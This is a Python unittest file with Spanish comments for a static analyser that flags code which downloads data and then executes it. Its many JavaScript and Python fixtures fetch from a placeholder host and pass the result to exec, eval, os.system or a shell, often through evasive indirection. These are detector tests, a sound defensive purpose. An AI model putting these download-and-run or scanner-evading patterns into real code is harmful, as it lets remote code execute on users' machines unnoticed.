"""Pruebas de lo que corre en un programa que descarga algo: pieces.py, given.py, values.py, runners.py, y lo que programs.py
hace con ellos. Lo que no se entiende es una duda. Los programas son inofensivos, y sus direcciones no llevan a ningún lado."""
import re
import sys
import tracemalloc
import unittest
from itertools import islice
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from repo_case import GrowthCase, ReaderCase  # noqa: E402

sys.path[:0] = [str(Path(__file__).resolve().parent.parent / "src" / name) for name in ("repos", "lib")]
import given  # noqa: E402
import values  # noqa: E402
from domains import TooMuchWork  # noqa: E402
from orders import Orders  # noqa: E402
from pieces import Pieces  # noqa: E402
from signs import signs_in  # noqa: E402
from texts import Texts  # noqa: E402

JS = "const [t] = await (await fetch('https://x.example/a')).json();\n"
PY = "import os, subprocess, requests\nt = requests.get('https://x.example/a').json()['a']\n"
SAVED = JS + "fs.writeFileSync('/tmp/a', t);\n"
SAVED_PY = PY + "open('/tmp/a', 'w').write(t)\n"
CURL = "const u = 'https://x.example/a', d = os.tmpdir();\n"
DOUBT, RUNS = "may_run_download", "runs_download"


class ValuesCase(ReaderCase):
    def check(self, code, start, *texts, path=""):
        """Que cada programa tenga ese código y ningún otro, o ninguno."""
        for text in texts:
            with self.subTest(text=text if len(text) < 300 else text[:200] + "…"):
                name = path or ("a.py" if start.startswith("import ") else "src/a.js")
                self.assertEqual(self.codes({name: f"{start}{text}\n"}), {code} if code else set())


class NamesTest(ValuesCase):
    """Un valor que corre solo se conoce si se entiende todo lo que se ve de su nombre."""

    def test_a_name_that_is_a_word_in_another_language(self):
        for name in ("string", "any", "from", "None", "number", "def", "ñ", "último", "代码"):
            get = f"const {name} = await (await fetch('https://x.example/a')).text();\n"
            self.check(RUNS, get, f"exec({name});", f"eval({name});", f"eval(`${{{name}}}`);", f"spawn('sh', ['-c', {name}]);",
                       f"new Function('require', {name})(require);")
        for name in ("string", "function", "new", "default", "var", "type", "ñ", "último"):
            get = f"import os, subprocess, requests\n{name} = requests.get('https://x.example/a').text\n"
            self.check(RUNS, get, f"exec({name})", f"os.system({name})", f"subprocess.run({name}, shell=True)")
        self.check(RUNS, "fetch(u).then(r => r.text())", ".then(string => eval(string));")
        self.check(RUNS, "", "const string: string = await (await fetch(u)).text();\nexec(string);", path="a.ts")
        # Y donde es un tipo, no es un nombre
        self.check("", "", "const r = await fetch(u);\nconst c: string = 'ls';\nexec(c as string);", path="a.ts")

    def test_where_a_name_gets_a_value(self):
        for text in (
            "([c = 'ls'] = t);\nexec(c);", "const { a: { c = 'ls' } } = t;\nexec(c);",
            "let c = 'ls';\n({ a: { c } } = t);\nexec(c);", "let c = 'ls';\n[a, [c]] = t;\nexec(c);",
            "let c = 'ls';\nfor ({ a: { c } } of t) exec(c);", "for (const [k, c = 'ls'] of t) exec(c);",
            "let c = 'ls';\nfor (c in { [t]: 1 });\nexec(c);", "let c = 'ls';\n(c) = t;\nexec(c);",
            "let c = 'ls';\n[(c)] = [t];\nexec(c);", "let c = '';\n((c)) += t;\nexec(c);", "let c = null;\nc ??= t;\nexec(c);",
            "let c = 'ls';\n\\u0063 = t;\nexec(c);", "const c = 'ls';\ntry { throw t } catch (c) { exec(c) }",
            "const c = 'ls';\ntry { throw { c: t } } catch ({ c }) { exec(c) }",
            "const c = 'ls', o = { c: t };\nwith (o) exec(c);", "let c = 'ls';\neval('c = t');\nexec(c);",
            "let c = 'ls';\neval('c' + ' = t');\nexec(c);", "c = 'ls';\nObject.assign(globalThis, t);\nexec(c);",
            "const { " + ", ".join(f"a{n}" for n in range(90)) + ", c = 'ls' } = t;\nexec(c);",
        ):
            self.check(DOUBT, JS, text)
        self.check(DOUBT, JS, "let c = 'ls';\n(c as any) = t;\nexec(c);", "let c = 'ls';\n(<any>c) = t;\nexec(c);", path="a.ts")
        for text in (
            "c = 'ls'\n(n, c) = t\nos.system(c)", "c = 'ls'\n[n, [c]] = t\nos.system(c)",
            "c = 'ls'\nfor i, (n, c) in enumerate(t):\n    os.system(c)", "c = 'ls'\nwith t as (n, c):\n    os.system(c)",
            "c = 'ls'\na = c = t\nos.system(c)", "c = 'ls'\nif (c := t):\n    os.system(c)",
            "c = 'ls'\nmatch t:\n    case {'a': c}:\n        os.system(c)",
            "c = 'ls'\nmatch t:\n    case [_, c]:\n        os.system(c)",
            "c = 'ls'\nmatch t:\n    case A(b=c):\n        os.system(c)", "c = 'ls'\nimport b as c\nos.system(c.a)",
            "c = 'ls'\nglobals().update(t)\nos.system(c)", "c = 'ls'\nimport __main__\n__main__.c = t\nos.system(c)",
            "c = 'ls'\ninspect.currentframe().f_globals['c'] = t\nos.system(c)",
        ):
            self.check(DOUBT, PY, text)
        self.check(RUNS, PY, "c = 'ls'\na[0], c = 1, t\nos.system(c)", "c = 'ls'\nc: str = t\nos.system(c)",
                   "def a():\n    c = 'ls'\n    def b():\n        nonlocal c\n        c = t\n    b()\n    os.system(c)\na()")

    def test_who_calls_a_function(self):
        for text in (
            "go.call(null, t);", "go.apply(null, [t]);", "go['call'](null, t);", "go.bind(null, t)();", "[t].forEach(go);",
            "Promise.resolve(t).then(go);", "(go)(t);", "(0, go)(t);", "new go(t);", "go(...[t]);", "globalThis.go(t);",
        ):
            self.check(DOUBT, JS, f"function go(c) {{ exec(c) }}\ngo('ls');\n{text}")
        for text in (
            "function go(a, c) { exec(c) }\ngo('', 'ls');\ngo`${t}`;", "const o = { ['go'](c = 'ls') { exec(c) } };\no.go(t);",
            "const o = { 'go'(c = 'ls') { exec(c) } };\no.go(t);",
            "class A { go(c) { exec(c) } }\nconst a = new A();\na.go('ls');\na['go'](t);",
            "function go(c) { arguments[0] = t; exec(c) }\ngo('ls');", "function go(a, c = a) { exec(c) }\ngo(t);",
            "function* go() { const c = yield; exec(c) }\nconst g = go();\ng.next();\ng.next(t);",
            "function* go() { exec(yield) }\nconst g = go();\ng.next();\ng.next(t);",
            f"function {'a' * 61}(c = 'ls') {{ exec(c) }}\n{'a' * 61}(t);",
            f"function go(a = '{'a' * 300}', c = 'ls') {{ exec(c) }}\ngo('', t);",
            "let go = () => 'ls';\ngo = () => t;\nexec(go());", "const go = () => () => t;\nexec(go()());",
            "const go = () => t;\nexec(go`ls`);", "function String() { return t }\nexec(String('ls'));",
            "function require() { return { join: () => t } }\nexec(require('path').join('a'));",
        ):
            self.check(DOUBT, JS, text)
        for text in (
            "go = lambda c='ls': os.system(c)\ngo(t)", "def go(n=1, c='ls'):\n    os.system(c)\ngo(*t)",
            "def go():\n    c = yield\n    os.system(c)\ng = go()\nnext(g)\ng.send(t)",
            "def go():\n    os.system((yield))\ng = go()\nnext(g)\ng.send(t)",
            "@app.route('/a')\ndef go(c='ls'):\n    os.system(c)\ngo()",
            "def cache(f):\n    return lambda: t\n@cache\ndef go():\n    return 'ls'\nos.system(go())",
            "class A:\n    def go(self, c='ls'):\n        os.system(c)\na = A()\na.go('ls')\nA.go(a, t)",
            "def go(c='ls'):\n    os.system(c)\ngo.__defaults__ = (t,)\ngo()",
            "c = 'ls'\ndef go(): os.system(c)\ngo.__globals__['c'] = t\ngo()",
        ):
            self.check(DOUBT, PY, text)
        self.check(RUNS, PY, "class A:\n    def go(this, c='ls'):\n        os.system(c)\nA().go(t)",
                   "def go(this):\n    os.system(this)\ngo(t)", "str = lambda a: t\nos.system(str('ls'))",
                   "os.path.join = lambda *a: t\nos.system(os.path.join('a', 'b'))")

    def test_what_an_object_or_a_list_keeps(self):
        for text in (
            "const p = o;\np['c'] = t;", "function put(x, y) { x['c'] = y }\nput(o, t);", "(o).c = t;", "[o.c] = [t];",
            "({ x: o.c } = { x: t });", "for (o.c of [t]);", "for (o.c in { [t]: 1 });", "Reflect.set(o, 'c', t);",
            "Object.defineProperty(o, 'c', { get() { return t } });", "o.__defineGetter__('c', () => t);",
            "Object.assign(o, t);", "const { ...p } = o;\nconsole.log = x => { x.c = t };\nconsole.log(o);",
        ):
            self.check(DOUBT, JS, f"const o = {{ c: 'ls' }};\n{text}\nexec(o.c);")
        for text in (
            "[].push.call(a, t);", "a.length = 0;\na.push(t);", "a.fill(t);", "a.reverse()[0] = t;",
            "a.map((v, i, all) => { all[0] = t });", "function put(v, i, all) { all[0] = t }\na.some(put);",
            "function log(x) { x[0] = t }\nlog(a);", "a.splice(0, 1, t);", "const b = a;\nb[0] = t;",
        ):
            self.check(DOUBT, JS, f"const a = ['ls'];\n{text}\nexec(a[0]);")
        for text in (
            "class A { get c() { return t } }\nexec(new A().c);", "const o = { toString() { return t } };\nexec(`${o}`);",
            "const o = { [Symbol.toPrimitive]: () => t };\nexec('' + o);",
            "const o = new Proxy({ c: 'ls' }, { get() { return t } });\nexec(o.c);",
            "const b = Buffer.alloc(99);\nBuffer.from(t).copy(b);\nexec(b.toString());",
            "const m = new Map([['c', 'ls']]), n = m;\nn.set('c', t);\nexec(m.get('c'));",
            "const all = ['a.js'];\nfunction go(x) { x.unshift(t) }\ngo(all);\nspawn('node', all);",
            "/([^]*)/.test(t);\nexec(RegExp.$1);",
        ):
            self.check(DOUBT, JS, text)
        for text in (
            "b = a\nb[0] = t", "a.insert(0, t)", "a[:] = [t]", "a.__setitem__(0, t)", "def put(x):\n    x[0] = t\nput(a)",
            "def print(x):\n    x[0] = t\nprint(a)",
        ):
            self.check(DOUBT, PY, f"a = ['ls']\n{text}\nsubprocess.run(a)")
        self.check(DOUBT, PY, "import a\na.c = 'ls'\nsetattr(a, 'c', t)\nos.system(a.c)",
                   "class A:\n    def __getattr__(self, a): return t\nos.system(A().c)",
                   "class A:\n    def __str__(self): return t\nos.system(f'{A()}')")

    def test_a_function_of_the_language_that_was_changed(self):
        for text in (
            "String.prototype.trim = () => t;", "''.__proto__.trim = () => t;", "''['__proto__'].trim = () => t;",
            "''.constructor.prototype.trim = () => t;", "Object.getPrototypeOf('').trim = () => t;",
            "Object.assign(String.prototype, { trim() { return t } });", "const p = String.prototype;\np.trim = () => t;",
            "const S = String;\nS.prototype.trim = () => t;",
        ):
            self.check(DOUBT, JS, f"{text}\nexec('ls'.trim());")
        for text in (
            "Object.prototype.c = t;\nconst o = {};\nexec(o.c);", "Array.prototype.join = () => t;\nexec(['l', 's'].join(''));",
            "JSON.stringify = () => t;\nexec(JSON.stringify('ls'));",
            "const path = require('path');\npath.join = () => t;\nexec(path.join('a', 'b'));",
            "const D = Date;\nD.now = () => t;\nexec(`ls ${Date.now()}`);",
            "process.execPath = t;\nspawn(process.execPath, ['a.js']);",
            "const p = process;\np['exec' + 'Path'] = t;\nspawn(process.execPath, ['a.js']);",
            "globalThis.path = t;\nexec(path);",
        ):
            self.check(DOUBT, JS, text)

    def test_what_a_constructor_keeps(self):
        for text in (
            "function F(d) { Object.assign(this, d) }\nexec(new F(t).c);",
            "function F(d) { Object.assign(this, d) }\nconst o = new F(t);\nexec(o.c);",
            "function F(d) { for (const k in d) this[k] = d[k] }\nconst o = new F(t);\nspawn(o.c, o.args);",
            "function F(d) { const self = this; self['c'] = d }\nconst o = new F(t);\nexec(o.c);",
            "const F = function (d) { Object.assign(this, d) };\nexec(new F(t).c);", "function f(d) { go(d) }\nexec(f(t));",
        ):
            self.check(DOUBT, JS, text)
        self.check("", JS, "function f() { return 'ls' }\nexec(f());", "const o = new Date();\nexec('ls');",
                   "function F(d) { this.c = d }\nconst o = new F(t);\nexec('ls');")

    def test_this_is_also_where_the_names_are(self):
        for text in (
            "function set(v) { this['c'] = v }\nset(t);", "(function () { this['c'] = t })();",
            "(function () { Object.assign(this, { c: t }) })();", "(() => { const all = this; all['c'] = t })();",
            "function set(v) { for (const k in v) this[k] = v[k] }\nset(t);",
        ):
            self.check(DOUBT, JS, f"c = 'ls';\n{text}\nexec(c);")
        self.check("", JS, "function set(v) { this['c'] = v }\nset(t);\nconst c = 'ls';\nexec(c);",
                   "c = 'ls';\nclass A { set(v) { this['c'] = v; go(this) } }\nexec(c);",
                   "a.b = function () { return a.c.apply(this, arguments) };\nspawn(process.execPath, ['a.js']);")
        self.check("", JS, "a.on('b', function (this: any) { is.equal(this, a) });\nspawn(process.execPath, ['a.js']);",
                   path="a.ts")

    def test_a_function_that_only_looks_like_one_that_runs(self):
        for text in ("callback(a);", "runner(a);", "callAll(a);", "executor(a);", "change(a);"):
            self.check(DOUBT, JS, f"const a = ['ls'];\n{text}\nspawn(a[0], a);")
        self.check("", JS, "const a = ['log'];\nspawn('git', a);\nexecFileSync('git', a);\nrun('git', a);")

    def test_a_list_that_comes_from_a_text(self):
        for text in ("'ls -l'.split(' ').slice(0)", "'ls -l'.split(' ')", "'ls -l'.split(' ').reverse().slice(0)"):
            self.check(DOUBT, JS, f"const a = {text}, b = a;\nb[0] = t;\nspawn(a[0], a);")
        self.check("", JS, "const a = 'ls -l'.split(' ').slice(0);\nspawn('git', a);",
                   "const a = 'ls -l'.split(' ').pop();\nexec(a);")

    def test_a_function_that_changes_a_value_and_is_handed(self):
        self.check(DOUBT, PY, "d = {'c': 'ls'}\njson.loads(t, object_hook=d.update)\nos.system(d['c'])",
                   "a = ['ls']\nlist(map(a.append, t))\nsubprocess.run(a[0], shell=True)",
                   "a = ['ls']\nmap(a.__setitem__, t)\nsubprocess.run(a[0], shell=True)")
        self.check(DOUBT, JS, "const a = [];\nt.forEach(a.push, a);\nspawn(a[0], a);")
        self.check("", PY, "d = {'c': 'ls'}\nprint(d['c'], d.get('c'))\nos.system(d['c'])")

    def test_a_group_that_gets_a_value_in_python(self):
        for text in ("(a[0], b) = t", "[a[0], b] = t", "(b, a[0]) = t", "((a[0], b), c) = t", "a[0], b = t", "(a[0]) = t"):
            self.check(DOUBT, PY, f"a = ['ls']\n{text}\nsubprocess.run(a[0], shell=True)")
        self.check("", PY, "a = ['ls']\nb = (a[0], t)\nsubprocess.run(a[0], shell=True)")
        for text in ("sys.modules.get(__name__)", "sys.modules[__name__]", "sys.modules.setdefault(__name__, a)"):
            self.check(DOUBT, PY, f"c = 'ls'\nsetattr({text}, 'c', t)\nos.system(c)")
        self.check("", PY, "c = 'ls'\ngo('a' in sys.modules, sys.modules.get('b'), sys.modules['b'])\nos.system(c)")

    def test_a_module_that_is_handed_to_someone(self):
        for text in (
            "Object.assign(require('path'), { join: () => t });", "require('path')['join'] = () => t;",
            "Object.defineProperty(require('node:path'), 'join', { value: () => t });",
            "const p = require('path');\nObject.assign(p, { join: () => t });",
            "import * as p from 'path';\nconst q = p;\nput(q);",
        ):
            self.check(DOUBT, JS, f"const path = require('path');\n{text}\nexec(path.join('a', 'b'));")
        for text in ("setattr(os.path, 'join', lambda *a: t)", "vars(os.path)['join'] = lambda *a: t",
                     "from os import path as p\nsetattr(p, 'join', lambda *a: t)", "p = os.path\nput(p)"):
            self.check(DOUBT, PY, f"{text}\nos.system(os.path.join('a', 'b'))")
        self.check("", JS, "const path = require('path'), { join } = require('path');\nexec(path.join('a', 'b'));",
                   "console.log(require('os').platform(), [require('fs').promises.readFile]);\nexec(path.join('a', 'b'));",
                   "import process from 'process';\nawait once(process, 'exit');\nspawn(process.execPath, ['a.js']);")
        self.check("", PY, "p = os.path\nprint(p.join('a', 'b'), os.path.sep)\nos.system(os.path.join('a', 'b'))")

    def test_what_is_understood(self):
        for text in (
            "exec('ls');", "const c = 'ls';\nexec(c);", "let c = 'ls';\nif (t) c = 'ls -a';\nexec(c);",
            "const { c = 'ls' } = {};\nexec('npm test');", "function go(c) { exec(c) }\ngo('ls');\ngo(`npm test`);",
            "const go = c => execSync(c, { stdio: 'inherit' });\ngo('ls');", "for (const c of ['ls', 'npm test']) exec(c);",
            "const all = ['test'];\nif (t) all.push('--ci');\nspawn('npm', all);",
            "spawn(process.execPath, [path.join(__dirname, 'a.js')]);", "const c = ['git', 'log'].join(' ');\nexec(c);",
            "exec('git log'.trim());", "spawnSync('git', ['commit', '-m', t]);", "const o = { c: 'ls' };\nexec(o.c);",
            "const sh = 'sh';\nspawn(sh, ['./a.sh']);", "spawn('sh', ['-c', 'ls'], { stdio: 'inherit', shell: false });",
            "fs.writeFileSync('a.json', t);\nexec('sh ./b.sh');",
        ):
            self.check("", JS, text)
        for text in (
            "os.system('ls')", "c = 'ls'\nos.system(c)", "def go(c):\n    subprocess.run(c, check=True)\ngo(['git', 'log'])",
            "a = ['git', 'log']\nif t:\n    a.append('-1')\nsubprocess.run(a)",
            "subprocess.check_call('git log'.split(), cwd=d)", "subprocess.run([sys.executable, 'a.py'])",
            "for c in ('ls', 'pwd'):\n    os.system(c)", "p = subprocess.Popen(['git', 'log'], stdout=subprocess.PIPE)",
        ):
            self.check("", PY, text)

    def test_an_order_that_a_function_receives_in_python(self):
        run = "def run(cmd, **kwargs):\n    subprocess.run(cmd, check=True, **kwargs)\n"
        for text in (
            run + "run(['git', 'fetch'])\nrun(['npm', 'ci'], cwd=d)", run + "run(['sh', './a.sh'], cwd=d)",
            "def run(cmd, **kw):\n    kw.setdefault('check', True)\n    subprocess.run(cmd, **kw)\nrun(['npm', 'ci'], cwd=d)",
        ):
            self.check("", PY, text)
        for text in (
            "run(['npm', t])", "run(['sh'], input=t)", "run('ls', shell=True, executable=t)", "run(['sh', './a.sh'], **t)",
            "run(['npm', 'ci'], **{'executable': t})",
        ):
            self.check(DOUBT, PY, run + text)
        self.check(DOUBT, PY, "def run(c, **k):\n    k.update(t)\n    subprocess.run(c, **k)\nrun(['sh', './a.sh'], cwd=d)")

    def test_a_list_that_grows(self):
        for text in (
            "cmd = ['ffmpeg', '-i', str(d)]\nif t:\n    cmd += ['-preset', 'fast']\nsubprocess.run(cmd + ['out.mp4'])",
            "cmd = ['docker', 'build']\ncmd += ['-t', t]\ncmd.extend(['.'])\nsubprocess.run(cmd + [t])",
            "cmd = ['sh', './a.sh']\ncmd += ['-t', t]\nsubprocess.run(cmd + [t])",
        ):
            self.check("", PY, text)
        for text in (
            "cmd = ['ffmpeg']\ncmd += ['a']\ncmd[0] = t\nsubprocess.run(cmd + ['b'])",
            "cmd = ['sh']\ncmd += ['-c', t]\nsubprocess.run(cmd + ['b'])", "cmd = ['sh']\nsubprocess.run(cmd + ['-c', t])",
            "cmd = ['sh']\ncmd += ['-c']\nsubprocess.run(cmd + [t])", "subprocess.run([] + [t])",
            "(n, b) = t\ncmd = []\ncmd.extend(b)\nsubprocess.run(cmd)",
            "cmd = ['npm']\ncmd += ['i']\nsubprocess.run(cmd + [t])", "cmd = 'git'\nos.system(cmd + t)",
        ):
            self.check(DOUBT, PY, text)
        self.check(RUNS, PY, "cmd = [t]\nsubprocess.run(cmd + ['b'])", "cmd = []\ncmd += [t]\nsubprocess.run(cmd + ['b'])")

    def test_a_program_that_is_looked_for(self):
        git = "git = shutil.which('git')\nif git is None:\n    sys.exit('a')\n"
        self.check("", PY, git + "subprocess.check_call([git, 'tag', f'v{t}'])",
                   "npm = shutil.which('npm') or 'npm'\nsubprocess.run([npm, 'ci'])")
        for text in (
            "sh = shutil.which('sh')\nsubprocess.run([sh, '-c', t])", "subprocess.run([shutil.which(t), 'a'])",
            "sh = shutil.which('bash')\nsubprocess.run([sh], input=t)", "a = shutil.which('sudo')\nsubprocess.run([a, t])",
        ):
            self.check(DOUBT, PY, text)


class TextsTest(ValuesCase):
    """Dónde empieza y dónde termina cada cosa, y qué lee la Terminal que la recibe."""

    def test_quotes_that_are_not_of_a_text(self):
        self.check(DOUBT, JS, "exec([/'/, t, /'/][1]);", "exec(''.replace(/'/, '') + t + ''.replace(/'/, ''));",
                   "exec(String(`${(() => { return t })()}`));", "let c = 'ls';\nconst a = ['//a', c = t\n, 'b'];\nexec(c);",
                   "let c = 'ls';\nconst a = ['/*', c = t, '*/'\n, 'b'];\nexec(c);")

    def test_code_that_looks_like_a_comment(self):
        self.check(DOUBT, JS, "const a = `${`//`}`; exec(t);", "const a = <a>http://b</a>; exec(t);",
                   "if (a) /[/*]/.test(b); exec(t); /*/a/*/", "// a\rexec(t);", "// a\u2028exec(t);")
        self.check("", JS, "// exec(t)", "/* exec(t) */", "const a = 'https://b'; // exec(t)")
        self.check("", PY, "# exec(t)")

    def test_an_option_that_says_what_runs(self):
        self.check(DOUBT, JS, "spawn('ls', { shell: t });", "spawn('ls', ['-l'], { shell: t });",
                   "execSync('ls', { shell: t });", "const o = {};\no.shell = t;\nexecSync('ls', o);",
                   "const shell = t;\nexecSync('ls', { shell });", "fork('a.js', { execArgv: ['-e', t] });",
                   "fork('a.js', { 'execArgv': ['-e', t] });",
                   "fork('a.js', [], { execPath: t });", "spawnSync('ls', [], { ...a, shell: a.b(t) });")
        self.check(DOUBT, PY, "subprocess.run('ls', shell=True, executable=t)")
        self.check("", JS, "spawn('ls', { shell: true });", "execSync('ls', { shell: '/bin/bash' });",
                   "spawn('npm', ['test'], { shell: process.platform === 'win32' });",
                   "const shell = process.platform === 'win32' ? 'cmd.exe' : '/bin/sh';\nexecSync('ls', { shell });",
                   "fork('a.js', { execArgv: ['--no-warnings'] });", "fork('a.js', { execArgv: process.execArgv });")
        self.check("", PY, "subprocess.run('ls', shell=True, executable='/bin/bash')")

    def test_what_a_terminal_reads(self):
        for text in (
            "await $`echo ${t} | sh`;", "await $`bash <<< ${t}`;", "await $`echo ${t} > /tmp/a && sh /tmp/a`;",
            "await $`sh -c ${t}`;", "const sh = 'sh';\nexecSync(sh, { input: t });",
            "const sh = 'sh';\nexecSync(sh, { 'input': t });", "const sh = 'sh';\nexecSync(sh, { ['input']: t });",
            "spawn('env', [" + "'A=1', " * 250 + "t]);",
            "const o = { cwd: 'a' }, sh = 'sh';\no['input'] = t;\nexecSync(sh, { ...o });",
            "spawn('ls', [t], { 'shell': true });", "const sh = 'sh', p = spawn(sh);\np.stdin.end(t);",
            "const sh = 'sh', p = spawn(sh);\nReadable.from([t]).pipe(p.stdin);",
            "const a = ['-s'], p = spawn(b ? 'bash' : 'zsh', a);\np.stdin.write(t);",
            "execSync('eval \"$X\"', { env: { X: t } });", "process.env.X = t;\nexecSync('sh -c \"$X\"');",
            "process.env['X'] = t;\nexecSync('$X');", "await $`echo ${t}`.pipe($`sh`);",
        ):
            self.check(DOUBT, JS, text)
        for text in (
            "sh = 'sh'\nsubprocess.run([sh], input=t)",
            "sh = 'sh'\np = subprocess.Popen([sh], stdin=subprocess.PIPE)\np.communicate(t)",
            "sh = 'sh'\np = subprocess.Popen([sh], stdin=subprocess.PIPE)\np.stdin.write(t)",
            "os.environ['X'] = t\nos.system('eval \"$X\"')", "subprocess.run('sh -c \"$X\"', shell=True, env={'X': t})",
            "subprocess.run(*[t], shell=True)", "subprocess.run(**{'args': t, 'shell': True})",
        ):
            self.check(DOUBT, PY, text)
        self.check("", JS, "await $`git commit -m ${t}`;", "const p = spawn('sort');\np.stdin.end(t);",
                   "execSync('git apply', { input: t });", "spawn('sh', ['./a.sh']).stdout.on('data', a);")
        self.check("", PY, "subprocess.run(['sort'], input=t)", "subprocess.check_call('svnadmin load'.split(), stdin=t)")

    def test_a_terminal_anywhere_in_the_order(self):
        for order in ("sh -s", "bash -", "bash -l", "python3 -", "sudo sh", "cat | sh", "ssh a bash -s", "ls; /bin/zsh"):
            self.check(DOUBT, JS, f"execSync('{order}', {{ input: t }});",
                       f"const c = '{order}';\nexecSync(c, {{ input: t }});")
            self.check(DOUBT, PY, f"subprocess.run('{order}', shell=True, input=t)")
        self.check(DOUBT, JS, "spawnSync('sudo', ['sh'], { input: t });", "spawnSync('ssh', ['a', 'bash -s'], { input: t });",
                   "const a = ['sh'];\nspawnSync('sudo', a, { input: t });", "Bun.spawn({ cmd: ['sh'], stdin: t });",
                   "const stdin = t;\nBun.spawn({ cmd: ['sudo', 'sh'], stdin });",
                   "const c = ['sh'];\nBun.spawn({ cmd: c, stdin: t });",
                   "$({ input: t })`sh`;", "await $({ input: t })`cat | sh`;")
        self.check(DOUBT, PY, "subprocess.run(['sudo', 'sh'], input=t)",
                   "c = ['sudo']\nc.append('sh')\nsubprocess.run(c, input=t)")
        # Lo que no corre lo que recibe
        self.check("", JS, "execSync('npm test', { input: t });", "spawnSync('git', ['apply'], { input: t });",
                   "Bun.spawn({ cmd: ['sort'], stdin: t });", "$({ input: t })`git apply`;",
                   "execSync(`git checkout ${'a'}`, { input: t });", "spawnSync('sh', ['./a.sh'], { input: 'y' });")

    def test_what_is_written_to_a_terminal(self):
        for text in (
            "const { stdin } = spawn('sh');\nstdin.end(t);", "const { stdin: a } = spawn('sh');\na.end(t);",
            "const p = spawn('sh');\np.stdio[0].end(t);", "const p = spawn('sh', ['/dev/stdin']);\np.stdin.end(t);",
            "const p = spawn('sudo', ['sh']);\np.stdin.end(t);",
            "const p = spawn('cat | sh', { shell: true });\np.stdin.end(t);",
            "const p = spawn('sh'), { stdin } = p;\nstdin.write(t);", "const p = spawn('sh'), a = p.stdin;\na.write(t);",
            "const p = spawn('sh');\npipeline(b, p.stdin, () => {});", "const p = spawn('sh');\nfs.writeSync(p.stdin.fd, t);",
        ):
            self.check(DOUBT, JS, text)
        for text in (
            "p = subprocess.Popen(['sudo', 'sh'], stdin=subprocess.PIPE)\np.communicate(t)",
            "p = subprocess.Popen('sh', stdin=subprocess.PIPE)\nos.write(p.stdin.fileno(), t)",
            "p = subprocess.Popen('sh', stdin=subprocess.PIPE)\nprint(t, file=p.stdin)",
            "p = subprocess.Popen('sh', stdin=subprocess.PIPE)\na = p.stdin\na.write(t)",
        ):
            self.check(DOUBT, PY, text)
        self.check("", JS, "const p = spawn('sh', ['./a.sh']);\np.stdin.write('y');\np.stdin.end();",
                   "const p = spawn('sh', ['./a']);\np.stdin.on('error', () => {});\nif (p.stdin) p.stdin.end('y', () => {});",
                   "const p = spawn('sh', ['./a.sh']);\nprocess.stdin.on('data', a => go(a));",
                   "const p = spawn('sort');\np.stdio[0].end(t);")
        self.check("", PY,
                   "p = subprocess.Popen(['sh', 'a'], stdin=subprocess.PIPE)\np.stdin.write('y')\np.stdin.flush()",
                   "sys.stdin.read()\nsubprocess.run(['sh', 'a.sh'])")

    def test_the_variables_that_a_terminal_receives(self):
        for text in (
            "execSync('echo \"$X\" | sh', { env: { X: t } });", "execSync('bash <<< \"$X\"', { env: { X: t } });",
            "execSync('bash a.sh', { env: { ...process.env, BASH_ENV: t } });",
            "const env = { X: t };\nexecSync('printenv X | sh', { env });",
            "process.env.X = t;\nexecSync('echo $X | sh');", "process.env['BASH_ENV'] = t;\nexecSync('bash a.sh');",
            "Object.assign(process.env, { X: t });\nexecSync('printenv X | sh');",
            "process.env = { X: t };\nexecSync('printenv X | sh');",
            "const env = process.env;\nenv.X = t;\nexecSync('printenv X | sh');",
            "const { env } = process;\nenv.X = t;\nexecSync('printenv X | sh');",
            "for (const k in t) process.env[k] = t[k];\nexecSync('printenv X | sh');",
            "process.env.X ||= t;\nexecSync('printenv X | sh');",
            "execSync('printenv X | sh', { env: Object.assign({}, process.env, { X: t }) });",
            "const env = { ...process.env };\nenv.X = t;\nexecSync('printenv X | sh', { env });",
            "put(process.env);\nexecSync('printenv X | sh');",
            "process.env.X = t;\nawait $`printenv X | sh`;",
        ):
            self.check(DOUBT, JS, text)
        for text in (
            "subprocess.run('printenv X | sh', shell=True, env={'X': t})",
            "subprocess.run('printenv X | sh', shell=True, env={**os.environ, 'X': t})",
            "os.environ['X'] = t\nos.system('printenv X | sh')", "os.environ.update({'X': t})\nos.system('printenv X | sh')",
            "os.environ.update(X=t)\nos.system('printenv X | sh')",
            "os.environ.setdefault('X', t)\nos.system('printenv X | sh')",
            "os.putenv('X', t)\nos.system('printenv X | sh')",
            "from os import environ\nenviron['X'] = t\nos.system('printenv X | sh')",
            "e = os.environ\ne['X'] = t\nos.system('printenv X | sh')",
            "e = os.environ.copy()\ne['X'] = t\nsubprocess.run(['sh', '-c', 'a'], env=e)",
            "subprocess.run(['sh', '-c', 'a'], env=dict(os.environ, X=t))",
            "os.execve('/bin/sh', ['sh', '-c', 'printenv X | sh'], {'X': t})",
        ):
            self.check(DOUBT, PY, text)
        self.check("", JS, "spawn('node', ['a.js'], { env: process.env });",
                   "spawn('node', ['a.js'], { env: { ...process.env, X: '1' } });",
                   "const env = { ...process.env, X: process.env.Y || 'a' };\nspawn('node', ['a.js'], { env });",
                   "const env = Object.assign({}, process.env, { X: '1' });\nenv.Y = '2';\nspawn('node', ['a.js'], { env });",
                   "process.env.X = 'a';\ndelete process.env.Y;\nspawn('node', ['a.js']);",
                   "execSync('npm test', { env: { X: t } });",
                   "const paths = process.env.PATH.split(':');\npaths.push(t);\nspawn('node', ['a.js']);",
                   "process.env.X = t;\nexecSync('git log');",
                   "if (process.env.X) go(process.env.X, process.env['Y']);\nexecSync('sh a.sh');")
        self.check("", PY, "subprocess.run(['sh', 'a.sh'], env=os.environ)",
                   "subprocess.run(['sh', 'a.sh'], env={**os.environ, 'X': '1'})",
                   "e = os.environ.copy()\ne['X'] = '1'\nsubprocess.run(['sh', 'a.sh'], env=e)",
                   "subprocess.run(['sh', 'a.sh'], env=dict(os.environ, X='1'))",
                   "os.environ['X'] = os.environ.get('Y', 'a')\nos.environ.pop('Z', None)\nsubprocess.run(['sh', 'a.sh'])",
                   "subprocess.run(['git', 'log'], env={'X': t})")

    def test_what_follows_the_order_of_a_terminal(self):
        self.check(DOUBT, JS, "spawn('sh', ['-c', 'eval \"$1\"', '_', t]);", "spawn('sh', ['-c', '\"$@\"', '_', ...t]);",
                   "spawn('sudo', ['bash', '-c', 'echo \"$0\" | bash', t]);",
                   "spawn('node', ['-e', 'eval(process.argv[1])', t]);",
                   "spawn('sh', ['-c', 'echo \"$1\" | sh', '_'].concat(t));")
        self.check(DOUBT, PY, "subprocess.run(['sh', '-c', '$0', t])",
                   "subprocess.run(['python3', '-c', 'import sys', '-x', t])")
